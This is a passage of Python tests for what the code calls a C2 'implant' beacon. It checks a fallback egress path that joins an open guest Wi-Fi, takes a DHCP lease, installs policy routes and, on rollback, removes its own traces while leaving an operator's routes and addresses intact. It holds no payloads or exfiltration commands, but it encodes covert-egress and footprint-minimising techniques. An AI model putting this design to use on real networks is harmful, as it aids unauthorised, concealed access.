        self.assertIn("ip addr del 192.168.9.42/24 dev wlan0", joined,
                      "the address the lease names was never taken off: %r"
                      % (joined,))
        self.assertTrue(rolled, answer)
        self.assertEqual(self.kernel_addresses, {})

        # And when the kernel refuses that delete, the answer says so
        # rather than calling the interface clean -- which is what the
        # rule reader alone could not see, on the pass after the one
        # that reported it.
        self.kernel_addresses["192.168.9.42"] = 24
        self.radio(beacon, fail_at="ip addr del")

        answer, rolled = beacon._radio_rollback_report(
            "wlan0", None, "a later outage")

        self.assertFalse(rolled, "the rollback called an interface clean "
                                 "while the leased address was still on it")
        self.assertIn("192.168.9.42", answer)

    def test_a_rule_read_that_fails_is_not_an_empty_interface(self):
        # `None` is not `[]`: an `ip` that is missing, or a netlink call
        # that fails, is not the answer "this rung has nothing here".
        # The address half of this reader was written with that
        # distinction and the rule half was not, so a rollback whose
        # rule read failed -- and whose `ip rule del` failed with it --
        # reported a clean interface with its own source rule still
        # installed.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.radio(beacon, fail_at="ip rule")

        answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a later outage")

        self.assertFalse(rolled)
        self.assertIn("could not then be asked", answer)
        self.assertTrue(self.kernel_rules,
                        "this test is not reproducing the case it is about")
        self.assertIsNone(beacon._radio_installed("wlan0"))

    def test_a_rollback_that_could_not_take_the_rule_off_says_so(self):
        # The other order: the address came off and the **rule** did
        # not, which the address read alone cannot see. A rule left
        # selecting a flushed table is inert, and the sentence that says
        # every step was rolled back is still wrong -- and the next
        # attempt's rollback will read that rule as an address to delete.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.radio(beacon, fail_at="ip rule del")

        answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a later outage")

        self.assertFalse(rolled)
        self.assertIn("still reports 192.168.9.42 on wlan0", answer)
        self.assertEqual(self.kernel_addresses, {},
                         "this test is not reproducing the case it is about")
        self.assertTrue(self.kernel_rules)

    def test_a_rollback_reads_the_interfaces_state_rather_than_claiming_it(
            self):
        # The sentence said "is down" whenever the rung had *run* the
        # down command. A refused `ip link set <iface> down` was then
        # reported as a down interface -- and an operator reading the
        # trail has no other source for it.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.sysfs(state="down")
        self.radio(beacon, fail_at="ip link set wlan0 down")
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertTrue(beacon._radio_raised,
                        "the rung did not raise the interface, so this test "
                        "is not about the case it names")
        # The kernel's answer after the refused down.
        self.sysfs(state="up")

        answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a later outage")

        # An interface this rung raised and could not put back down is a
        # step that did not come off: the sentence says so and the flag
        # rung 4 reads says so too.
        self.assertFalse(rolled)
        self.assertIn("it is up.", answer)
        self.assertNotIn("this process did not change it", answer,
                         "the rung raised this interface, so it did not "
                         "find it up: %r" % (answer,))
        # And the flag keeps the fact, so the *next* attempt's rollback
        # still knows it has an interface to put down. Cleared
        # unconditionally, it left the radio up for the rest of the
        # deployment: the next attempt recomputes the flag from an
        # interface that is now up and concludes it found it that way.
        self.assertTrue(beacon._radio_raised)

    def test_a_clean_rollback_says_the_kernel_agrees(self):
        # The other direction, because a sentence that can only report
        # failure is as useless as one that can only report success.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.sysfs(state="down")
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a later outage")

        self.assertTrue(rolled)
        self.assertIn("nothing of this rung's left on wlan0", answer)
        self.assertIn("is down", answer)
        self.assertEqual(self.kernel_addresses, {})
        self.assertEqual(self.kernel_rules, [])

    def test_a_rollback_that_cannot_ask_the_kernel_does_not_claim_clean(self):
        # A reading that failed is not the answer "none": an `ip` that is
        # not there, or a timeout, must not be reported as an interface
        # with nothing of this rung's on it. That is the species this
        # whole method was rewritten for, one level further out.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.radio(beacon, fail_at="ip -o addr show")

        answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a later outage")

        self.assertFalse(rolled)
        self.assertIn("could not then be asked", answer)
        self.assertNotIn("has been rolled back,", answer)

    def test_a_failure_rolls_back_every_command_it_ran(self):
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon, fail_at="ip rule add")
        answer = beacon._exec_egress("radio")

        self.assertIn("[error]", answer)
        joined = [" ".join(argv) for argv in ran]
        for undo in ("ip route del default via 192.168.9.1 dev wlan0 "
                     "table 100",
                     "ip addr del 192.168.9.42/24 dev wlan0",
                     "iw dev wlan0 disconnect",
                     "ip link set wlan0 down"):
            self.assertIn(undo, joined, joined)
        # **And the one whose effect is a process.** `-1` bounds the
        # first acquisition and does not stop `dhclient` daemonising once
        # it has a lease, and nothing ended it -- so every attempt left a
        # client renewing on the guest SSID for the life of the device,
        # from an unknown MAC, after a rollback whose own sentence says
        # every step was undone. With its own `-pf`, because the default
        # pid file is shared with rung 4's client and a release ends
        # whatever that file names.
        released = [command for command in joined
                    if command.startswith("dhclient -r")]
        # Two: one before the acquire, which ends whatever a previous
        # attempt left -- `dhclient` overwrites a pid file rather than
        # refusing to start beside a live client, so each repeat of this
        # rung orphaned a daemon nothing on the device named any more --
        # and one in the rollback.
        self.assertEqual(len(released), 2, joined)
        for command in released:
            with self.subTest(command=command):
                self.assertIn("-pf", command)
                # In `/run` and not under the state directory, which
                # survives a reboot: `dhclient -r` signals whatever pid
                # the file names with no check of any kind, and an end of
                # the beacon that skips the rollback -- SIGKILL, OOM, a
                # power cut -- leaves the file naming a number that
                # belongs to something else after the next boot.
                self.assertIn("-pf " + self.pid_path, command)
                self.assertIn("-sf /bin/true", command)
        # **Not an `index()`**, because the two releases are argv-
        # identical -- so `index` found the *acquire's*, which precedes
        # the disconnect however the rollback behaves, and a mutation
        # that released after disassociating survived 371 tests. The
        # claim is that nothing releases at or after the disconnect, so
        # the tail is what to look in.
        tail = joined[joined.index("iw dev wlan0 disconnect"):]
        self.assertNotIn(
            released[0], tail,
            "the lease was released after the interface was disconnected, "
            "so the DHCPRELEASE left from nowhere and the guest network "
            "holds the lease until it expires: %r" % (tail,))

    def promote_file(self, iface="wlan0", value="0"):
        """`promote_secondaries` for `iface`, as a file this can read back.

        The knob that decides whether deleting a primary address takes
        the secondaries in its subnet with it -- measured on a real
        kernel, and 0 by default, which is why an operator's own address
        on the radio's network went with this rung's.
        """
        root = os.path.join(self.root, "proc-promote", iface)
        os.makedirs(root, exist_ok=True)
        path = os.path.join(root, "promote_secondaries")
        with open(path, "w") as handle:
            handle.write("%s\n" % value)
        real = beacon_mod.Beacon._radio_promote

        def promote(name, wanted, _path=path):
            if name != iface:
                return None
            with open(_path, "r") as handle:
                before = handle.read().strip()
            with open(_path, "w") as handle:
                handle.write("%s\n" % wanted)
            self.promoted.append((name, wanted))
            return before

        self.promoted = []
        patcher = mock.patch.object(beacon_mod.Beacon, "_radio_promote",
                                    staticmethod(promote))
        patcher.start()
        self.addCleanup(patcher.stop)
        return path

    def sysfs(self, iface="wlan0", state="down", operstate=None):
        """What the kernel says about the interface, as files.

        **Both files**, because the two say different things: `flags`
        carries `IFF_UP`, the administrative state this rung's own steps
        are about, and `operstate` is the operational one -- which reads
        `unknown` or `down` for an administratively-up radio that has
        not associated, measured. A fixture with only the second could
        not tell "nobody brought it up" from "up, no carrier".

        And by default the two **disagree**, which is what makes the
        second file load-bearing rather than decoration: `operstate`
        carries the opposite of `flags` unless a test says otherwise, so
        a reader that took it would answer every one of these questions
        backwards. Written down because nothing in the implant reads it,
        and a file nothing reads is the shape of a fixture arm that
        stops meaning anything.
        """
        root = os.path.join(self.root, "sysfs-%s-%s" % (state, operstate))
        os.makedirs(os.path.join(root, iface), exist_ok=True)
        with open(os.path.join(root, iface, "operstate"), "w") as handle:
            handle.write((operstate or ("down" if state == "up" else "up"))
                         + "\n")
        with open(os.path.join(root, iface, "flags"), "w") as handle:
            handle.write("0x1003\n" if state == "up" else "0x1002\n")
        patcher = mock.patch.object(beacon_mod, "_RADIO_SYSFS", root)
        patcher.start()
        self.addCleanup(patcher.stop)
        return root

    def test_a_route_left_is_named_whether_or_not_there_is_a_lease(self):
        # The reading used to be "a default whose gateway is the
        # *current* lease's router", so the rung's own route from an
        # earlier lease was neither replayed nor named -- it simply did
        # not appear, and `route_left` said `""`. It asks the table for
        # any metric-less default on the device now, which needs no
        # lease at all: a lease removed by hand, or a rung that never
        # got as far as one, no longer blinds it.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.kernel_addresses["192.168.9.7"] = 24       # an operator's
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted)
        os.remove(os.path.join(restarted._way_out_state_dir,
                               "way_out_radio.lease"))

        with self.assertLogs("raccoon.c2", level="WARNING") as logs:
            restarted._way_out_sweep_radio()

        self.assertIn("still holds", "\n".join(logs.output))
        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertEqual(swept["route_left"],
                         "default via 192.168.9.1 dev wlan0",
                         "a route left in the table was not named: %r"
                         % (swept,))

    def test_an_operators_address_in_the_same_subnet_survives_the_delete(self):
        # Deleting a **primary** address removes every secondary in its
        # subnet on that device -- measured on a real kernel, where
        # `promote_secondaries` is 0 by default: the rung's own
        # `192.168.9.58/24` came off and an operator's `192.168.9.7/24`
        # went with it, under a sentence saying this rung deletes
        # exactly what it added. With the flag at 1 the secondary is
        # promoted instead; measured both ways. So the rollback raises
        # it for the one command and puts it back.
        path = self.promote_file(value="0")
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        beacon.stop()

        self.assertIn(("wlan0", "1"), self.promoted,
                      "the delete ran with the kernel still taking "
                      "secondaries: %r" % (self.promoted,))
        with open(path, "r") as handle:
            self.assertEqual(handle.read().strip(), "0",
                             "the knob was left where this rung put it, "
                             "which is residue nothing records")
        # And the order: raised before the delete, restored after it.
        self.assertEqual([value for _name, value in self.promoted],
                         ["1", "0"],
                         "the knob was not put back around the delete: %r"
                         % (self.promoted,))

    def test_the_real_knob_reader_writes_and_answers(self):
        # Driven against a real file rather than a stand-in: the test
        # above replaces the method, so it pins the *call order* and
        # nothing about the reader. Two mutations proved it -- delete
        # the write, or make it answer None always, and the whole module
        # still passed.
        root = os.path.join(self.root, "proc-real")
        os.makedirs(os.path.join(root, "wlan0"), exist_ok=True)
        path = os.path.join(root, "wlan0", "promote_secondaries")
        with open(path, "w") as handle:
            handle.write("0\n")
        template = os.path.join(root, "%s", "promote_secondaries")

        beacon = self.beacon(tap=self.open_ssid())
        with mock.patch.object(beacon_mod, "_PROMOTE_SECONDARIES", template):
            self.assertEqual(beacon._radio_promote("wlan0", "1"), "0",
                             "the reader did not answer the old value")
            with open(path, "r") as handle:
                self.assertEqual(handle.read().strip(), "1",
                                 "the reader did not write the new value")
            # And putting it back is the same call with the old value.
            self.assertEqual(beacon._radio_promote("wlan0", "0"), "1")
            with open(path, "r") as handle:
                self.assertEqual(handle.read().strip(), "0")
            # A value already in place is not rewritten, and is still
            # answered: the restore then has nothing to do.
            self.assertEqual(beacon._radio_promote("wlan0", "0"), "0")
            # A device with no such file answers None rather than
            # raising, which is what stops the caller writing back a
            # value it never took.
            self.assertIsNone(beacon._radio_promote("nosuch0", "1"))

    def test_a_knob_that_cannot_be_read_does_not_get_a_value_put_back(self):
        # `None` is "this file could not be read or written", and the
        # caller must not then write a value it never took: the delete
        # runs with whatever the device has, which is what happened
        # before this existed.
        beacon = self.beacon(tap=self.open_ssid())
        self.assertIsNone(
            beacon._radio_promote("nosuchdev0", "1"),
            "a device with no such file answered with a value")

    def test_an_interfaces_state_is_read_from_the_kernel(self):
        # **The administrative state**, which is what every reader of
        # this asks about: whether this rung brought the interface up,
        # and whether a `ip link set <iface> down` it asked for
        # happened. `operstate` is the *operational* state, and a
        # station-mode radio has no carrier until it associates --
        # measured: an administratively-up interface with no carrier
        # reads `unknown` or `down`, which is indistinguishable from one
        # nobody raised. So an operator's own up-but-unassociated radio
        # was read as down and downed by the rollback, and a refused
        # `down` was read as a success.
        beacon = self.beacon(tap=self.open_ssid())
        for state, operstate, expected in (
                ("up", "up", True),
                ("up", "unknown", True),
                ("up", "down", True),
                ("up", "dormant", True),
                ("down", "down", False),
                ("down", "unknown", False)):
            with self.subTest(state=state, operstate=operstate):
                self.sysfs(state=state, operstate=operstate)
                self.assertEqual(beacon._radio_is_up("wlan0"), expected)
        # And an interface the kernel says nothing about reads as down,
        # which is the direction that keeps the rollback's promise: it
        # then undoes the step it is about to take.
        self.assertFalse(beacon._radio_is_up("nonesuch"))

    def test_a_rollback_leaves_an_interface_it_found_up_alone(self):
        # The rollback downs the interface, and it used to do that
        # whatever it found. One failed attempt therefore left the radio
        # down -- and a down radio answers `iw scan` with nothing, so the
        # scout publishes no SSID, the gate declines this rung before the
        # verb that raises the interface can run, and the rung is gone
        # for the rest of the deployment. An interface that was already
        # up can also be carrying an operator's own management address.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.sysfs(state="up")
        ran = self.radio(beacon, fail_at="ip rule add")

        answer = beacon._exec_egress("radio")

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("[error]", answer)
        self.assertEqual([c for c in joined if c == "ip link set wlan0 down"],
                         [], joined)
        self.assertIn("is up, which this process did not change", answer,
                      "the refusal claims the interface is down, or claims "
                      "this rung raised it: %r" % answer)

    def test_a_rollback_downs_an_interface_it_raised(self):
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.sysfs(state="down")
        ran = self.radio(beacon, fail_at="ip rule add")

        answer = beacon._exec_egress("radio")

        self.assertIn("ip link set wlan0 down",
                      [" ".join(argv) for argv in ran])
        self.assertIn("is down", answer)

    def test_the_lease_and_pid_files_are_not_dhclients_0644(self):
        # The page's footprint table says 0600 in a 0700 directory, and
        # `dhclient` writes both of its files 0644. The directory
        # contains them either way, so the cost was the claim -- and a
        # claim about the forensic footprint is the one this design says
        # has to be right.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        paths = [os.path.join(beacon._way_out_state_dir,
                              "way_out_radio.lease"), self.pid_path]
        for path in paths:
            with open(path, "w") as handle:
                handle.write("x")
            os.chmod(path, 0o644)

        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        for path in paths:
            with self.subTest(path=os.path.basename(path)):
                self.assertEqual(
                    oct(os.stat(path).st_mode & 0o777), oct(0o600),
                    "%s is %s" % (path,
                                  oct(os.stat(path).st_mode & 0o777)))

    def test_a_repeat_on_a_different_address_takes_both_off(self):
        # `ip addr replace B` does not remove `A`, and `ip rule add from
        # B` does not remove `from A` -- so a repeat that landed on a
        # different address left the first one configured, with its
        # lease already released to the server: a duplicate address on an
        # open network from a device impersonating an IP phone, under a
        # rollback whose sentence says everything the rung could have
        # installed was undone. `dhclient` appends, so the lease file is
        # the record of every address this rung installed.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        first = ("lease {\n  fixed-address 192.168.9.42;\n"
                 "  option subnet-mask 255.255.255.0;\n"
                 "  option routers 192.168.9.1;\n}\n")
        second = first + ("lease {\n  fixed-address 192.168.9.99;\n"
                          "  option subnet-mask 255.255.252.0;\n"
                          "  option routers 192.168.9.1;\n}\n")

        ran = self.radio(beacon, lease=first)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        ran = self.radio(beacon, lease=second)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        for address, prefix in (("192.168.9.42", 24), ("192.168.9.99", 22)):
            with self.subTest(address=address):
                self.assertIn("ip addr del %s/%d dev wlan0"
                              % (address, prefix), joined,
                              "%s was left on the radio: %r"
                              % (address, joined))
                self.assertIn(
                    "ip rule del from %s table 100 pref 29999" % address,
                              joined)

    def test_a_repeat_attempt_takes_the_first_ones_address_off(self):
        # The DHCP arm, which is the ordinary case of a second attempt: a
        # guest network that stops answering. The rollback was called
        # with `address=None` there, so its `ip addr del` was skipped and
        # the *previous* attempt's address stayed on the radio after the
        # sentence that says every step was rolled back -- with its rule
        # and its scoped route removed, and its lease just released, so
        # the server believes that address is free and will hand it to
        # another client.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        del ran[:]

        # The second attempt, with DHCP failing: the lease file is still
        # the first attempt's, which is the only record of what is
        # configured.
        failing = self.radio(beacon, fail_at="dhclient -1")
        answer = beacon._exec_egress("radio")

        joined = [" ".join(argv) for argv in failing]
        self.assertIn("[error]", answer)
        self.assertIn("ip addr del 192.168.9.42/24 dev wlan0", joined,
                      "the first attempt's address was left on the radio: "
                      "%r" % (joined,))
        self.assertIn("ip rule del from 192.168.9.42 table 100 pref 29999",
                      joined)

    def test_a_route_that_is_not_this_rungs_is_not_this_rungs_to_delete(self):
        # The rollback ran `ip route flush table 100`, which deletes
        # every route an operator has in that table -- on devices this
        # rung has never named -- and nothing here could put one back.
        # Nothing reserves table 100: it is the number every Linux
        # policy-routing document uses for its example, which is the
        # ruling `_RADIO_RULE_PREF` already makes about the *rules* in
        # it. Measured on a real kernel: three operator routes in table
        # 100, one of them on another interface, all gone after one
        # rollback whose sentence says every step the rung could have
        # taken was undone -- and whose read-back looks only at
        # addresses and rules, so it reported the interface clean.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = ["10.200.0.0/24 via 192.168.77.1 dev wlan0",
                  "172.30.0.0/24 dev mgmt0 scope link"]
        self.kernel_table_routes[:] = list(theirs)
        # And the address those routes need to be valid at all: a route
        # through a device the kernel has no address on is one the
        # kernel deletes when the last address goes -- measured, per
        # device and per last address. An operator with a route through
        # the radio holds an address on it, and without one this test
        # would be asserting about a state the kernel does not keep.
        self.kernel_addresses["192.168.77.9"] = 24
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route flush" in c], [],
                         "the rollback flushed a table it shares with "
                         "whoever else uses 100: %r" % (joined,))
        self.assertIn("ip route del default via 192.168.9.1 dev wlan0 table 100", joined)
        for route in theirs:
            with self.subTest(route=route):
                self.assertIn(route, self.kernel_table_routes,
                              "an operator's own route in table 100 was "
                              "deleted by this rung's rollback: %r"
                              % (self.kernel_table_routes,))
        self.assertEqual(
            [spec for spec in self.kernel_table_routes
             if spec.startswith("default") and "wlan0" in spec], [],
            "the rung's own route was left in the table: %r"
            % (self.kernel_table_routes,))

    def test_the_route_the_install_displaced_is_put_back(self):
        # `ip route replace` overwrites a route with the same **key**
        # silently, and the key is the destination, the table and the
        # metric -- **not** the device and not the gateway. So the
        # install takes any metric-less default in table 100, on
        # whatever interface: measured on a real kernel, an operator's
        # `default via 10.0.0.1 dev eth9` was gone after the rung
        # installed its own on `wlan0`, while a `metric 50` default
        # beside it was untouched. The first form of this ledger looked
        # for a default on the radio's *device*, found none, and recorded
        # nothing.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.0.0.1 dev eth9"
        # A different metric is a different key: this one is not
        # displaced and must not be touched or recorded.
        other_key = "default via 192.168.77.1 dev wlan0 metric 50"
        # The operator's own address, for the reason above: their routes
        # through this device do not outlive its last address.
        self.kernel_addresses["192.168.77.9"] = 24
        # A multipath default too, printed as a head and one leg per
        # line: `ip` puts the legs on continuation lines, so a per-line
        # reader cannot see the devices at all -- and neither half is a
        # spec `ip route replace` takes. Ordered with the keys this
        # install does **not** take first, so that a reader which
        # ignored the metric would return one of those instead.
        multipath = ("10.55.0.0/16 metric 7 nexthop via 192.168.9.1 dev "
                     "wlan0 weight 1 nexthop via 10.0.0.2 dev eth9 weight 1")
        self.kernel_table_routes[:] = [other_key, multipath, theirs]
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_displaced, theirs,
                         "the route this install displaces was not read: %r"
                         % (beacon._radio_displaced,))
        self.assertIn("default via 192.168.9.1 dev wlan0",
                      self.kernel_table_routes,
                      "the rung's own route is not installed: %r"
                      % (self.kernel_table_routes,))
        self.assertNotIn(theirs, self.kernel_table_routes,
                         "this test no longer exercises a displaced route")
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip route replace table 100 %s" % theirs, joined,
                      "the route this rung's `replace` displaced was not put "
                      "back: %r" % (joined,))
        # **After the interface is disassociated and downed**, because
        # that deletes every route through it: a replay before it is a
        # route restored three commands too early, which is the ordering
        # `nac_bypass.stop()` was corrected for.
        replay = joined.index("ip route replace table 100 %s" % theirs)
        self.assertTrue(
            all(index < replay for index, command in enumerate(joined)
                if command.startswith("iw dev wlan0 disconnect")),
            "the displaced route was replayed before the interface was "
            "disassociated: %r" % (joined,))
        self.assertIn(theirs, self.kernel_table_routes)
        self.assertIn(other_key, self.kernel_table_routes,
                      "a default at another metric was taken: %r"
                      % (self.kernel_table_routes,))
        self.assertIn(multipath, self.kernel_table_routes,
                      "a multipath route in the table was taken: %r"
                      % (self.kernel_table_routes,))
        self.assertEqual(
            [spec for spec in self.kernel_table_routes
             if spec == "default via 192.168.9.1 dev wlan0"], [],
            "the rung's own route was left in the table: %r"
            % (self.kernel_table_routes,))

    def test_the_status_words_the_kernel_prints_are_taken_out(self):
        # `ip route show` prints `linkdown` for a route through a
        # carrier-down device and `replace` refuses the whole spec with
        # it in -- measured on a real kernel, and said in a comment for
        # three rounds without a test. A carrier-down radio is the
        # ordinary state of one whose association just dropped, which
        # is when a rollback runs.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs + " linkdown"]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        self.assertEqual(beacon._radio_displaced, theirs,
                         "a status word the kernel prints and `replace` "
                         "refuses was kept in the record: %r"
                         % (beacon._radio_displaced,))

    def test_a_multipath_default_is_recorded_whole(self):
        # `ip` prints a multipath route as a head and one tab-indented
        # `nexthop` line per leg, and neither half is a spec `ip route
        # replace` takes -- the head alone answers "No such device". A
        # per-line reader records the head, and the rollback then
        # replays something the kernel refuses while reporting that it
        # put the route back. `nac_bypass._route_entries` made this
        # ruling first; the radio rung's ledger cites that function.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = ("default proto static nexthop via 10.0.0.1 dev eth9 "
                  "weight 1 nexthop via 10.0.0.2 dev eth8 weight 1")
        self.kernel_table_routes[:] = [theirs]
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        self.assertEqual(beacon._radio_displaced, theirs,
                         "the multipath route was recorded without its "
                         "legs: %r" % (beacon._radio_displaced,))
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        # **And the table comes first in that command.** Both replays
        # appended it, and `ip` parses left to right: `replace default
        # nexthop via A dev x nexthop via B dev y table 100` is `Error:
        # "nexthop" or end of line is expected instead of "table"`, exit
        # 255 -- measured. So the one shape this rung goes to the
        # trouble of joining from `ip route show`'s continuation lines
        # was the one shape it could never put back, and the assertion
        # here spelled the broken order, which is why nothing said so.
        self.assertIn("ip route replace table 100 %s" % theirs, joined,
                      "the multipath route was not put back whole: %r"
                      % (joined,))
        self.assertIn(theirs, self.kernel_table_routes,
                      "the kernel refused the command this rung built: %r"
                      % (self.kernel_table_routes,))

    def reset_kernel(self):
        """Forget every route, rule and address, for a test that loops."""
        del self.kernel_table_routes[:]
        del self.kernel_rules[:]
        self.kernel_addresses.clear()
        self.kernel_elsewhere.clear()
        self.kernel_table_used = False

    def trail(self, beacon):
        """The beacon's own append-only trail, as a list of entries."""
        path = os.path.join(beacon._way_out_state_dir, "way_out_trail.jsonl")
        if not os.path.exists(path):
            return []
        with open(path, "r") as handle:
            return [json.loads(line) for line in handle.read().splitlines()]

    def test_the_teardown_and_the_sweep_are_both_on_the_trail(self):
        # The trail is the only record that outlives the process, and it
        # is what the page calls the thing that makes a burned implant a
        # lesson instead of a mystery. Every *attempt* wrote a line and
        # neither teardown did, so a trail read after a deployment said
        # the radio rung had been taken up and never said it came down
        # -- and the sweep's line is the one that matters most of the
        # three, because nobody watched the process that left the rung
        # behind.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        beacon.stop()

        events = [entry.get("event") for entry in self.trail(beacon)]
        self.assertIn("rollback", events,
                      "the teardown left no line: %r" % (self.trail(beacon),))
        rollback = [entry for entry in self.trail(beacon)
                    if entry.get("event") == "rollback"][0]
        self.assertEqual(rollback["verb"], "radio")
        self.assertIn("stopping", rollback["why"])
        self.assertGreater(rollback["at"], 0)
        # **And whether it finished**, which is the half
        # `_radio_rollback` throws away: a line that says "a rollback
        # happened" and nothing about whether it left an address on an
        # open network is a claim by omission on the one record that
        # outlives the process. Its sibling in the sweep carries it.
        self.assertTrue(rollback["rolled"])
        self.assertIn("rolled back", rollback["outcome"])

        # And a process that was killed instead: the next one sweeps,
        # and says so where it can still be read.
        again = self.beacon(tap=self.open_ssid())
        self.onboard(again)
        self.radio(again)
        self.assertNotIn("[error]", again._exec_egress("radio"))
        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted)
        restarted._way_out_sweep_radio()

        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"]
        self.assertTrue(swept, "the sweep left no line: %r"
                        % (self.trail(restarted),))
        self.assertEqual(swept[-1]["verb"], "radio")
        self.assertTrue(swept[-1]["found"],
                        "the line does not say what was found")
        self.assertIn("rolled", swept[-1],
                      "the line does not say whether it finished")

    def test_a_teardown_that_leaves_something_says_so_on_the_trail(self):
        # The value and not the key: `rolled` was asserted as present
        # and never as true or false, so a line that said `true` over
        # residue -- which three measured defects did -- passed. Both
        # directions, on both lines, because the trail is what the page
        # rests "a lesson instead of a mystery" on.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        # The kernel refuses to take the address off from here on, which
        # is the state the rollback's own sentence calls "neither this
        # implant's nor free".
        self.radio(beacon, fail_at="ip addr del")

        beacon.stop()

        rollback = [entry for entry in self.trail(beacon)
                    if entry.get("event") == "rollback"][-1]
        self.assertFalse(rollback["rolled"],
                         "the teardown left an address on an open network "
                         "and the trail says it finished: %r" % (rollback,))
        self.assertIn("192.168.9.42", rollback["outcome"])

        # And the sweep's line, the same way: residue installed by a
        # process that is then killed, and a kernel that will not take
        # the address off for the process that sweeps.
        again = self.beacon(tap=self.open_ssid())
        self.onboard(again)
        self.radio(again)
        self.assertNotIn("[error]", again._exec_egress("radio"))
        third = self.beacon(tap=self.open_ssid())
        self.onboard(third)
        self.radio(third, fail_at="ip addr del")
        third._way_out_sweep_radio()

        swept = [entry for entry in self.trail(third)
                 if entry.get("event") == "sweep"][-1]
        self.assertFalse(swept["rolled"],
                         "the sweep left residue and said it finished: %r"
                         % (swept,))

    def test_the_sweep_finds_residue_without_a_discoverable_radio(self):
        # The mark is read first and the interface second. Asking
        # `_radio_iface()` first made the whole sweep depend on a reader
        # that answers "no wireless interface on this host" for reasons
        # that have nothing to do with the residue -- a radio whose
        # driver did not come back after the power cut that killed the
        # process, a USB adapter its policy refuses -- and those are the
        # same events. Measured on a real kernel: with the rule, the
        # address and the lease all present, an interface that did not
        # look like a radio made the sweep return in silence.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        ran = self.radio(restarted)
        with mock.patch.object(restarted, "_radio_iface",
                               lambda: (None, "no wireless interface on "
                                              "this host")):
            restarted._way_out_sweep_radio()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual(self.kernel_rules, [],
                         "the rule was left because the radio no longer "
                         "looked like one: %r" % (self.kernel_rules,))
        self.assertEqual(self.kernel_addresses, {})
        self.assertTrue([c for c in joined if c.startswith("ip -o addr show")],
                        "the device was never looked up: %r" % (joined,))
        self.assertTrue([entry for entry in self.trail(restarted)
                         if entry.get("event") == "sweep"])

    def test_a_sweep_whose_replay_takes_back_its_own_route_says_it_rolled(
            self):
        # **The cell no test had: an operator's address on the radio
        # *and* a recorded displacement, with a successful replay.**
        #
        # A fresh process has `_radio_route == ""`, so
        # `_radio_rollback_report` never deletes the rung's own route,
        # sees it still held, and writes `rolled: false` with a
        # sentence quoting it. `_radio_replay_ledger` then overwrites
        # exactly that route with the operator's -- and returned
        # `rolled` unchanged. So one append-only line said
        # `rolled: false` and "it is **not** clean" about a box whose
        # table, rules and addresses were all the operator's, beside
